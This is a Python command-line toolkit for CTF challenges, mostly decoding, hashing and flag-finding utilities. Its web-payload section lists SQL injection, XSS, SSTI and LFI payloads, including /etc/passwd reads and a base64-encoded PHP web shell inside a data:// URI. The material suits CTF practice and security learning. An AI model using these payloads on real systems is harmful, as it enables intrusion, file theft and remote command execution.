#!/usr/bin/env python3
"""
CTF Quick Solvers
Collection of quick solve scripts for common CTF challenge patterns.
"""

import base64
import binascii
import codecs
import hashlib
import itertools
import re
import string
import struct
from typing import Optional, List, Dict, Any, Tuple
from urllib.parse import quote, unquote
import click
from rich.console import Console
from rich.panel import Panel
from rich.table import Table

console = Console()


# =============================================================================
# ENCODING/DECODING
# =============================================================================

def decode_all(data: str) -> Dict[str, str]:
    """Try all common decodings"""
    results = {}

    # Base64
    try:
        decoded = base64.b64decode(data + "=" * (4 - len(data) % 4)).decode('utf-8', errors='ignore')
        if decoded.isprintable():
            results["base64"] = decoded
    except:
        pass

    # Base32
    try:
        decoded = base64.b32decode(data + "=" * (8 - len(data) % 8)).decode('utf-8', errors='ignore')
        if decoded.isprintable():
            results["base32"] = decoded
    except:
        pass

    # Hex
    try:
        decoded = bytes.fromhex(data).decode('utf-8', errors='ignore')
        if decoded.isprintable():
            results["hex"] = decoded
    except:
        pass

    # URL encoding
    try:
        decoded = unquote(data)
        if decoded != data:
            results["url"] = decoded
    except:
        pass

    # ROT13
    decoded = codecs.decode(data, 'rot_13')
    if decoded != data:
        results["rot13"] = decoded

    # Binary
    try:
        if all(c in '01 ' for c in data):
            binary = data.replace(' ', '')
            decoded = ''.join(chr(int(binary[i:i+8], 2)) for i in range(0, len(binary), 8))
            if decoded.isprintable():
                results["binary"] = decoded
    except:
        pass

    # Octal
    try:
        if all(c in '01234567 ' for c in data):
            parts = data.split()
            decoded = ''.join(chr(int(p, 8)) for p in parts)
            if decoded.isprintable():
                results["octal"] = decoded
    except:
        pass

    # ASCII decimal
    try:
        parts = re.split(r'[ ,]+', data)
        if all(p.isdigit() and int(p) < 256 for p in parts):
            decoded = ''.join(chr(int(p)) for p in parts)
            if decoded.isprintable():
                results["decimal"] = decoded
    except:
        pass

    return results


def caesar_all(text: str) -> List[Tuple[int, str]]:
    """Try all Caesar cipher shifts"""
    results = []
    for shift in range(1, 26):
        decoded = ""
        for c in text:
            if c.isalpha():
                base = ord('A') if c.isupper() else ord('a')
                decoded += chr((ord(c) - base + shift) % 26 + base)
            else:
                decoded += c
        results.append((shift, decoded))
    return results


def xor_single_byte(data: bytes) -> List[Tuple[int, str]]:
    """Try XOR with all single bytes"""
    results = []
    for key in range(256):
        decoded = bytes(b ^ key for b in data)
        try:
            text = decoded.decode('utf-8', errors='ignore')
            if text.isprintable() and len(text) > 0:
                # Score by printable characters
                score = sum(1 for c in text if c in string.printable)
                results.append((key, text, score))
        except:
            pass
    results.sort(key=lambda x: -x[2])
    return [(k, t) for k, t, _ in results[:10]]


def detect_encoding(data: str) -> str:
    """Detect the encoding type of data"""
    if re.match(r'^[A-Za-z0-9+/]+=*$', data):
        return "Likely Base64"
    if re.match(r'^[A-Z2-7]+=*$', data, re.I):
        return "Likely Base32"
    if re.match(r'^[0-9a-fA-F]+$', data) and len(data) % 2 == 0:
        return "Likely Hex"
    if re.match(r'^[01]+$', data) and len(data) % 8 == 0:
        return "Likely Binary"
    if '%' in data:
        return "Likely URL encoded"
    if re.match(r'^[\d, ]+$', data):
        return "Likely ASCII decimal"
    return "Unknown encoding"


# =============================================================================
# HASH ANALYSIS
# =============================================================================

HASH_PATTERNS = {
    32: "MD5",
    40: "SHA-1",
    56: "SHA-224",
    64: "SHA-256 / SHA3-256",
    96: "SHA-384 / SHA3-384",
    128: "SHA-512 / SHA3-512",
}

def identify_hash(hash_str: str) -> str:
    """Identify hash type by length and format"""
    hash_str = hash_str.strip()
    if not re.match(r'^[0-9a-fA-F]+$', hash_str):
        return "Not a valid hash (contains non-hex characters)"

    length = len(hash_str)
    if length in HASH_PATTERNS:
        return HASH_PATTERNS[length]

    return f"Unknown hash type (length: {length})"


def hash_string(text: str) -> Dict[str, str]:
    """Generate common hashes of a string"""
    data = text.encode()
    return {
        "MD5": hashlib.md5(data).hexdigest(),
        "SHA-1": hashlib.sha1(data).hexdigest(),
        "SHA-256": hashlib.sha256(data).hexdigest(),
        "SHA-512": hashlib.sha512(data).hexdigest(),
    }


# =============================================================================
# FLAG PATTERNS
# =============================================================================

FLAG_PATTERNS = [
    r'flag\{[^}]+\}',
    r'FLAG\{[^}]+\}',
    r'ctf\{[^}]+\}',
    r'CTF\{[^}]+\}',
    r'W1\{[^}]+\}',  # WannaGame format
    r'picoCTF\{[^}]+\}',
    r'HTB\{[^}]+\}',
    r'DUCTF\{[^}]+\}',
]

def find_flags(text: str) -> List[str]:
    """Find potential flags in text"""
    flags = []
    for pattern in FLAG_PATTERNS:
        matches = re.findall(pattern, text, re.I)
        flags.extend(matches)

    # Also try base64 decoded
    try:
        decoded = base64.b64decode(text + "=" * (4 - len(text) % 4)).decode('utf-8', errors='ignore')
        for pattern in FLAG_PATTERNS:
            matches = re.findall(pattern, decoded, re.I)
            flags.extend(matches)
    except:
        pass

    return list(set(flags))


# =============================================================================
# WEB PAYLOADS
# =============================================================================

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "' OR 1=1--",
    "\" OR \"1\"=\"1",
    "admin'--",
    "' UNION SELECT NULL--",
    "' UNION SELECT 1,2,3--",
    "1' ORDER BY 1--",
    "1' ORDER BY 10--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "'-alert(1)-'",
    "\"><script>alert(1)</script>",
    "{{7*7}}",  # SSTI test
    "${7*7}",   # SSTI test
]

SSTI_PAYLOADS = {
    "jinja2": "{{7*7}}",
    "twig": "{{7*7}}",
    "freemarker": "${7*7}",
    "velocity": "#set($x=7*7)$x",
    "smarty": "{$smarty.version}",
    "mako": "${7*7}",
    "erb": "<%= 7*7 %>",
}

LFI_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2F..%2F..%2Fetc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
]


def generate_sqli_union(columns: int) -> List[str]:
    """Generate UNION SELECT payloads for given column count"""
    payloads = []
    nulls = ",".join(["NULL"] * columns)
    payloads.append(f"' UNION SELECT {nulls}--")

    # With positions
    positions = ",".join([str(i) for i in range(1, columns + 1)])
    payloads.append(f"' UNION SELECT {positions}--")

    # Common data extraction
    payloads.append(f"' UNION SELECT {'NULL,' * (columns-1)}@@version--")
    payloads.append(f"' UNION SELECT {'NULL,' * (columns-1)}user()--")
    payloads.append(f"' UNION SELECT {'NULL,' * (columns-1)}database()--")

    return payloads


# =============================================================================
# BINARY/PWN HELPERS
# =============================================================================

def p32(n: int) -> bytes:
    """Pack 32-bit little endian"""
    return struct.pack('<I', n)


def p64(n: int) -> bytes:
    """Pack 64-bit little endian"""
    return struct.pack('<Q', n)


def u32(data: bytes) -> int:
    """Unpack 32-bit little endian"""
    return struct.unpack('<I', data)[0]


def u64(data: bytes) -> int:
    """Unpack 64-bit little endian"""
    return struct.unpack('<Q', data)[0]


def cyclic(length: int, n: int = 4) -> bytes:
    """Generate cyclic pattern"""
    charset = string.ascii_lowercase
    result = []
    for combo in itertools.product(charset, repeat=n):
        result.append(''.join(combo))
        if len(''.join(result)) >= length:
            break
    return ''.join(result)[:length].encode()


def cyclic_find(pattern: bytes, n: int = 4) -> int:
    """Find offset in cyclic pattern"""
    pattern_str = pattern.decode() if isinstance(pattern, bytes) else pattern
    charset = string.ascii_lowercase
    offset = 0
    for combo in itertools.product(charset, repeat=n):
        chunk = ''.join(combo)
        if pattern_str in chunk:
            return offset + chunk.index(pattern_str)
        offset += len(chunk)
        if offset > 10000:
            break
    return -1


# =============================================================================
# CLI INTERFACE
# =============================================================================

@click.group()
def cli():
    """CTF Quick Solvers - Common challenge patterns"""
    pass


@cli.command()
@click.argument('data')
def decode(data):
    """Decode data with all common encodings"""
    console.print(f"\n[bold]Input:[/bold] {data[:100]}{'...' if len(data) > 100 else ''}")
    console.print(f"[bold]Detected:[/bold] {detect_encoding(data)}\n")

    results = decode_all(data)

    if results:
        table = Table(title="Decoded Results")
        table.add_column("Encoding", style="cyan")
        table.add_column("Result")

        for encoding, result in results.items():
            table.add_row(encoding, result[:100] + ("..." if len(result) > 100 else ""))

        console.print(table)
    else:
        console.print("[yellow]No successful decodings found[/yellow]")


@cli.command()
@click.argument('text')
def caesar(text):
    """Try all Caesar cipher shifts"""
    console.print(f"\n[bold]Input:[/bold] {text}\n")

    table = Table(title="Caesar Cipher Shifts")
    table.add_column("Shift", style="cyan")
    table.add_column("Result")

    for shift, result in caesar_all(text):
        table.add_row(str(shift), result)

    console.print(table)


@cli.command()
@click.argument('hash_value')
def hashid(hash_value):
    """Identify hash type"""
    result = identify_hash(hash_value)
    console.print(f"\n[bold]Hash:[/bold] {hash_value}")
    console.print(f"[bold]Type:[/bold] {result}")


@cli.command()
@click.argument('text')
def genhash(text):
    """Generate common hashes of text"""
    hashes = hash_string(text)

    table = Table(title=f"Hashes of '{text}'")
    table.add_column("Algorithm", style="cyan")
    table.add_column("Hash")

    for algo, hash_val in hashes.items():
        table.add_row(algo, hash_val)

    console.print(table)


@cli.command()
@click.argument('text')
def flags(text):
    """Find flag patterns in text"""
    found = find_flags(text)

    if found:
        console.print("\n[bold green]Flags found:[/bold green]")
        for flag in found:
            console.print(f"  {flag}")
    else:
        console.print("[yellow]No flags found in text[/yellow]")


@cli.command()
@click.option('--columns', '-c', default=5, help='Number of columns')
def sqli(columns):
    """Generate SQL injection payloads"""
    console.print(Panel.fit("[bold]SQL Injection Payloads[/bold]"))

    console.print("\n[bold]Basic Payloads:[/bold]")
    for p in SQLI_PAYLOADS:
        console.print(f"  {p}")

    console.print(f"\n[bold]UNION SELECT ({columns} columns):[/bold]")
    for p in generate_sqli_union(columns):
        console.print(f"  {p}")


@cli.command()
def xss():
    """Show XSS payloads"""
    console.print(Panel.fit("[bold]XSS Payloads[/bold]"))

    for p in XSS_PAYLOADS:
        console.print(f"  {p}")


@cli.command()
def ssti():
    """Show SSTI payloads by template engine"""
    console.print(Panel.fit("[bold]SSTI Payloads[/bold]"))

    table = Table()
    table.add_column("Engine", style="cyan")
    table.add_column("Payload")

    for engine, payload in SSTI_PAYLOADS.items():
        table.add_row(engine, payload)

    console.print(table)


@cli.command()
def lfi():
    """Show LFI payloads"""
    console.print(Panel.fit("[bold]LFI Payloads[/bold]"))

    for p in LFI_PAYLOADS:
        console.print(f"  {p}")


@cli.command()
@click.argument('address')
def pack(address):
    """Pack address for exploit (hex or int)"""
    try:
        if address.startswith('0x'):
            addr = int(address, 16)
        else:
            addr = int(address)

        console.print(f"\n[bold]Address:[/bold] {hex(addr)}")
        console.print(f"[bold]p32:[/bold] {p32(addr).hex()} = {repr(p32(addr))}")
        console.print(f"[bold]p64:[/bold] {p64(addr).hex()} = {repr(p64(addr))}")

    except ValueError:
        console.print("[red]Invalid address format[/red]")


@cli.command()
@click.argument('length', type=int)
def pattern(length):
    """Generate cyclic pattern"""
    pat = cyclic(length)
    console.print(f"\n[bold]Pattern ({length} bytes):[/bold]")
    console.print(pat.decode())


if __name__ == "__main__":
    cli()
